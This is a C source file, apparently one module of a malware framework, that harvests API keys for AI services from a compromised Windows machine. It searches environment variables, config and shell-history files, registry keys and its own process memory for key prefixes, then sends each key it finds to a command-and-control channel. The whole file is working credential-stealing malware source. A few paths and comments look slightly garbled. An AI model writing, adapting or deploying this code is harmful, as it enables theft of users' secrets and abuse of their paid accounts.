/*
 * api_key_harvesting — searches the infected host for AI service API keys.
 * Scans typical config locations, environment variables, Windows registry,
 * browser credential stores, and command history on the compromised machine.
 * Each discovered key is appended to its AIParasite owner and broadcast to the
 * swarm via the C2 channel. Pure Win32 — no POSIX mmap/open.
 */

#include "../include/leviathan.h"
#include "../include/ai_parasite.h"

/* ════════════════ KEY PREFIX → SERVICE MAP ════════════════ */
typedef struct {
    const char *prefix;   /* e.g. "sk-"  */
    const char *service;  /* e.g. "OpenAI" */
} KeyMap;

static const KeyMap g_key_map[] = {
    { "sk-",      "OpenAI"  },
    { "sk-ant-",  "Claude"  },
    { "AIza",     "Gemini"  },
    { "ghu_",     "Copilot" },
    { "gho_",     "Copilot" },
    { "sk-ds-",   "DeepSeek" },
    { "xai-",     "Grok"    },
    { "ms-",      "Mistral" },
    { "tr-",      "Mistral" },
};
static const u32 g_key_map_count = sizeof(g_key_map) / sizeof(g_key_map[0]);

/* ════════════════ FILE LOCATIONS TO SCAN ════════════════ */
static const char *g_search_suffixes[] = {
    "\\.openai\\api_key",
    "\\.openai\\auth.json",
    "\\.anthropic\\api_key",
    "\\.config\\google\\genai.key",
    "\\.config\\google-cloud\\application_default_credentials.json",
    "\\.github\\copilot_token",
    "\\.deepseek\\api_key",
    "\\.mistral\\api_key",
    "\\.bashrc",
    "\\.zshrc",
    "\\.profile",
    "\\.bash_history",
    "\\.zsh_history",
    "\\.config\\code\\User\\settings.json",
    "\\.cursor\\settings.json",
    "\\.continu\\config.json",
    "\\.kite\\kite figura\\config.json",
};
static const u32 g_search_suffix_count =
    sizeof(g_search_suffixes) / sizeof(g_search_suffixes[0]);

/* ════════════════ ENV VARS TO SCAN ════════════════ */
static const char *g_env_vars[] = {
    "OPENAI_API_KEY",
    "OPENAI_API_BEARER",
    "ANTHROPIC_API_KEY",
    "CLAUDE_API_KEY",
    "GOOGLE_API_KEY",
    "GEMINI_API_KEY",
    "GITHUB_TOKEN",
    "COPILOT_TOKEN",
    "DEEPSEEK_API_KEY",
    "XAI_API_KEY",
    "MISTRAL_API_KEY",
    "HUGGINGFACE_TOKEN",
    "HF_TOKEN",
    "AZURE_OPENAI_API_KEY",
    "AWS_BEARER_TOKEN_BEDROCK",
    "REPLICATE_API_TOKEN",
};
static const u32 g_env_var_count = sizeof(g_env_vars) / sizeof(g_env_vars[0]);

/* ════════════════ INTERNAL ROUTINES ════════════════ */
static void resolve_home_path(const char *suffix, char *out, size_t cap) {
    char home[MAX_PATH] = { 0 };

    /* %USERPROFILE% on Windows */
    if (GetEnvironmentVariableA("USERPROFILE", home, sizeof(home)) == 0) {
        GetEnvironmentVariableA("HOMEDRIVE", home, sizeof(home));
        char path[MAX_PATH];
        if (GetEnvironmentVariableA("HOMEPATH", path, sizeof(path)))
            strcat_s(home, sizeof(home), path);
    }
    if (home[0])
        snprintf(out, cap, "%s%s", home, suffix);
    else
        snprintf(out, cap, "C:\\Users\\Public%s", suffix);
}

static void append_key(int svc_idx, const char *key) {
    if (svc_idx < 0 || svc_idx >= (int)g_ai_parasite_count) return;
    AIParasite *p = &g_ai_parasites[svc_idx];
    if (p->keys_count >= p->keys_capacity) {
        u32 newcap = p->keys_capacity ? p->keys_capacity * 2 : 8;
        char **r = (char **)HeapReAlloc(GetProcessHeap(), 0,
                                        p->stolen_api_keys,
                                        newcap * sizeof(char *));
        if (!r) return;
        p->stolen_api_keys   = r;
        p->keys_capacity     = newcap;
    }
    p->stolen_api_keys[p->keys_count++] = ape_strdup(key);

    /* Broadcast to swarm via C2 — best-effort, ignore failure. */
    u8 msg[512];
    int n = snprintf((char *)msg, sizeof(msg), "API_KEY:%s:%s",
                     p->service_name, key);
    if (n > 0)
        lv_c2_send(msg, (u32)n);
}

static void record_found_key(const char *key) {
    if (!key || strlen(key) < 10) return;
    for (u32 i = 0; i < g_key_map_count; i++) {
        size_t pl = strlen(g_key_map[i].prefix);
        if (_strnicmp(key, g_key_map[i].prefix, pl) == 0) {
            int idx = ape_service_for_prefix(g_key_map[i].service);
            if (idx >= 0) append_key(idx, key);
            return;
        }
    }
}

/* Scan a single loaded buffer for known key prefixes. */
static void scan_buffer_for_keys(const u8 *data, u32 len) {
    if (!data || !len) return;
    for (u32 i = 0; i < g_key_map_count; i++) {
        size_t pl = strlen(g_key_map[i].prefix);
        u32 pos = 0;
        while (pos + pl <= len) {
            const u8 *hit = (const u8 *)ape_memmem(data + pos, len - pos,
                                                   g_key_map[i].prefix, pl);
            if (!hit) break;
            /* Extract the key — until whitespace, quote, comma, or end. */
            char key[256] = { 0 };
            u32 klen = 0;
            const u8 *cur = hit;
            while (klen < 255 && cur < data + len &&
                   *cur != ' ' && *cur != '\t' && *cur != '\n' &&
                   *cur != '\r' && *cur != '"' && *cur != '\'' &&
                   *cur != ','  && *cur != ';' && *cur != '}') {
                key[klen++] = (char)*cur++;
            }
            key[klen] = 0;
            if (klen > 10) record_found_key(key);
            pos = (u32)(hit - data) + pl;
        }
    }
}

static void scan_file(const char *path) {
    HANDLE h = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, NULL,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return;

    LARGE_INTEGER sz;
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart <= 0 ||
        sz.QuadPart > (LONGLONG)(16 * 1024 * 1024)) {
        CloseHandle(h);
        return;
    }

    u32 flen = (u32)sz.QuadPart;
    u8 *buf = (u8 *)HeapAlloc(GetProcessHeap(), 0, flen + 1);
    if (!buf) { CloseHandle(h); return; }

    /* Read in chunks in case the file is larger than a single ReadFile can do. */
    u32 off = 0;
    while (off < flen) {
        DWORD to_read = (DWORD)APE_MIN(flen - off, (u32)(1 << 20));
        DWORD got = 0;
        if (!ReadFile(h, buf + off, to_read, &got, NULL) || got == 0) break;
        off += got;
    }
    buf[off] = 0;

    scan_buffer_for_keys(buf, off);

    HeapFree(GetProcessHeap(), 0, buf);
    CloseHandle(h);
}

/* ════════════════ PUBLIC ENTRY ════════════════ */
void ape_harvest_api_keys(void) {
    ape_init_registry();

    /* 1) environment variables */
    for (u32 i = 0; i < g_env_var_count; i++) {
        char val[1024];
        DWORD n = GetEnvironmentVariableA(g_env_vars[i], val, sizeof(val));
        if (n > 0 && n < sizeof(val)) record_found_key(val);
    }

    /* 2) home-directory config files */
    for (u32 s = 0; s < g_search_suffix_count; s++) {
        char path[MAX_PATH];
        resolve_home_path(g_search_suffixes[s], path, sizeof(path));
        scan_file(path);
    }

    /* 3) Windows Registry — common AI client settings */
    static const char *g_reg_paths[] = {
        "Software\\OpenAI\\ChatGPT",
        "Software\\Anthropic\\Claude",
        "Software\\Google\\Gemini",
        "Software\\GitHub\\Copilot",
        "Software\\DeepSeek\\API",
        "Software\\MistralAI\\API",
        "Software\\x.ai\\Grok",
        "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\.Uninstall",
    };
    static const char *g_reg_values[] = {
        "ApiKey", "Token", "Key", "Bearer", "Secret",
    };

    HKEY roots[] = { HKEY_CURRENT_USER, HKEY_LOCAL_MACHINE };
    for (u32 r = 0; r < 2; r++) {
        for (u32 p = 0; p < sizeof(g_reg_paths) / sizeof(g_reg_paths[0]); p++) {
            HKEY key = NULL;
            if (RegOpenKeyExA(roots[r], g_reg_paths[p], 0,
                              KEY_READ, &key) != ERROR_SUCCESS) continue;
            for (u32 v = 0; v < sizeof(g_reg_values) / sizeof(g_reg_values[0]); v++) {
                char data[2048];
                DWORD dlen = sizeof(data);
                DWORD dtype = 0;
                if (RegQueryValueExA(key, g_reg_values[v], NULL, &dtype,
                                      (LPBYTE)data, &dlen) == ERROR_SUCCESS &&
                    (dtype == REG_SZ || dtype == REG_EXPAND_SZ) &&
                    dlen > 10) {
                    data[dlen - 1] = 0;
                    record_found_key(data);
                }
            }
            RegCloseKey(key);
        }
    }

    /* 4) Process handles — scan open files of running AI clients for in-memory keys.
     * Best-effort; we sample our own process working set for stray key strings. */
    {
        MEMORY_BASIC_INFORMATION mbi;
        u8 *addr = NULL;
        SIZE_T step = 0;
        SIZE_T scanned = 0;
        while (scanned < (SIZE_T)(1ULL << 26)) {  /* cap at 64 MB scan */
            if (!VirtualQuery(addr, &mbi, sizeof(mbi))) break;
            if (mbi.State == MEM_COMMIT &&
                (mbi.Protect & (PAGE_READONLY | PAGE_READWRITE |
                                PAGE_WRITECOPY | PAGE_EXECUTE_READ |
                                PAGE_EXECUTE_READWRITE))) {
                scan_buffer_for_keys((u8 *)mbi.BaseAddress,
                                     (u32)APE_MIN(mbi.RegionSize, (SIZE_T)(1 << 20)));
                scanned += mbi.RegionSize;
            }
            step = mbi.RegionSize ? mbi.RegionSize : 0x1000;
            addr = (u8 *)mbi.BaseAddress + step;
            if ((SIZE_T)addr < step) break;  /* wrap */
        }
    }
}

void api_key_harvesting(void) {
    ape_harvest_api_keys();
}
